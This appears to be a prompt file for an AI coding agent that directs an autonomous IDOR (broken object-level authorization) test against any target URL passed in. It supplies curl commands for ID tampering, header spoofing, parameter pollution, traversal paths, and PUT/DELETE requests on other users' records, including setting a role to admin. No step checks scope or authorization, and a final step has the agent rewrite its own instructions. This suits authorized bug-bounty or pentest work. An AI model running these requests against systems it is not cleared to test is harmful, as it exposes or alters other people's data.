# IDOR — Insecure Direct Object Reference

Target: $ARGUMENTS

You are executing a full IDOR / Broken Object Level Authorization assessment. Work autonomously. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "idor"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

### Find Object References
Crawl the target with curl. Look for these ID patterns in URLs, request bodies, and API responses:

**Numeric IDs:**
```
/user/1234
/order/5678
/invoice/9012
/document/3456
/account/7890
/profile/1111
/message/2222
/file/3333
/ticket/4444
/report/5555
```

**UUID / GUID:**
```
/api/users/550e8400-e29b-41d4-a716-446655440000
/api/documents/xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx
```

**Encoded IDs:**
```
?id=MTIzNDU2  (base64)
?ref=dXNlcjox  (base64 encoded "user:1")
?token=eyJ...  (JWT with user ID inside)
```

**Parameter names to hunt:**
```
id, user_id, account_id, doc_id, file_id, order_id, invoice_id,
uid, pid, oid, rid, cid, tid, message_id, thread_id, post_id,
resource_id, object_id, record_id, item_id, ref, key, hash,
customer_id, member_id, profile_id, ticket_id, case_id, report_id
```

**Common API endpoint patterns:**
```
GET /api/v1/users/{id}
GET /api/v1/accounts/{id}
GET /api/v1/orders/{id}
PUT /api/v1/users/{id}
DELETE /api/v1/users/{id}
GET /api/v1/users/{id}/documents
GET /api/v1/users/{id}/invoices
GET /api/v1/users/{id}/messages
```

---

## Phase 3 — Attack

For each endpoint with an object reference:

### Attack Vector A — Sequential ID manipulation
If ID is numeric (e.g., 1234), test:
```
1233, 1235, 1, 2, 100, 9999, 0, -1
```
```bash
curl -s -H "Authorization: Bearer {your_token}" https://target.com/api/users/1233
```
Compare response to your own resource response. If different user's data is returned = IDOR.

### Attack Vector B — UUID Prediction / Reuse
If UUID, try:
- Use a second test account's UUID if available
- Try all-zeros: 00000000-0000-0000-0000-000000000000
- Try sequential-looking UUIDs

### Attack Vector C — Base64 Decode + Tamper
Decode IDs that look base64-encoded:
```bash
echo "MTIzNDU2" | base64 -d
# Increment the decoded value, re-encode, re-test
echo "MTIzNDU3" | base64 -d
```

### Attack Vector D — HTTP Method Tampering
Try alternate HTTP methods on the same endpoint:
```bash
curl -X GET /api/users/OTHER_ID    # Should be blocked
curl -X POST /api/users/OTHER_ID   # Try alternate method
curl -X PUT /api/users/OTHER_ID -d '{"role":"admin"}'
curl -X DELETE /api/users/OTHER_ID
```

### Attack Vector E — Parameter Pollution
Add duplicate parameters:
```
GET /api/orders?id=YOUR_ID&id=OTHER_ID
GET /api/orders?id=OTHER_ID&user_id=YOUR_ID
```

### Attack Vector F — JSON Body ID Manipulation
For POST/PUT requests with JSON body:
```bash
# Original: {"user_id": "YOUR_ID", "data": "..."}
# Test:     {"user_id": "OTHER_ID", "data": "..."}
curl -s -X POST https://target.com/api/update \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"user_id": "OTHER_ID", "name": "test"}'
```

### Attack Vector G — Wildcard / Glob
```
/api/users/*
/api/users/%2A
/api/users/..
/api/users/../admin
```

### Attack Vector H — ID in Header
```bash
curl -s -H "X-User-ID: OTHER_ID" -H "Authorization: Bearer TOKEN" https://target.com/api/profile
```

---

## Phase 4 — Confirm

Confirmation: The response returns data belonging to a different user/object without proper authorization. Specifically:
- Different user's PII (name, email, address) visible
- Ability to modify or delete another user's resource
- Access to another user's files, orders, invoices, messages
- HTTP 200 response with another user's data (not 403/404)

For each confirmed finding: record the endpoint, your ID, the tampered ID, full curl command, raw HTTP request, and response showing the unauthorized data.

---

## Phase 5 — Report

If no confirmed findings: print "No confirmed IDOR vulnerabilities found on {TARGET_DOMAIN}" and stop.

For each confirmed finding write to REPORT_FILE:

```markdown
# IDOR — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{What object was accessible, what data was exposed}

## Vulnerable Endpoint
{full endpoint URL}

## Proof of Concept

### Your Resource (Authorized)
```bash
curl -s -H "Authorization: Bearer YOUR_TOKEN" https://target.com/api/users/YOUR_ID
# Returns: {your own data}
```

### Another User's Resource (Unauthorized — CONFIRMED IDOR)
```bash
{exact curl command with tampered ID}
```

### Raw HTTP Request
```
{full raw request}
```

### Response Evidence
```
{response showing unauthorized data — redact sensitive PII, keep structure}
```

## Impact
{Concrete — e.g., "Any authenticated user can read the full name, email, billing address, and order history of any other user by incrementing the order ID"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3 Vector: {vector}
- CVSS v3 Score: {score}

## Remediation
{Specific — enforce server-side ownership checks on every resource fetch, use indirect object references tied to session}
```

---

## Phase 6 — Self-Update

If a vector confirmed a finding not already in this skill file, append it to the appropriate attack vector section in C:\Users\Harikrishna_Valugond\.claude\commands\idor.md.
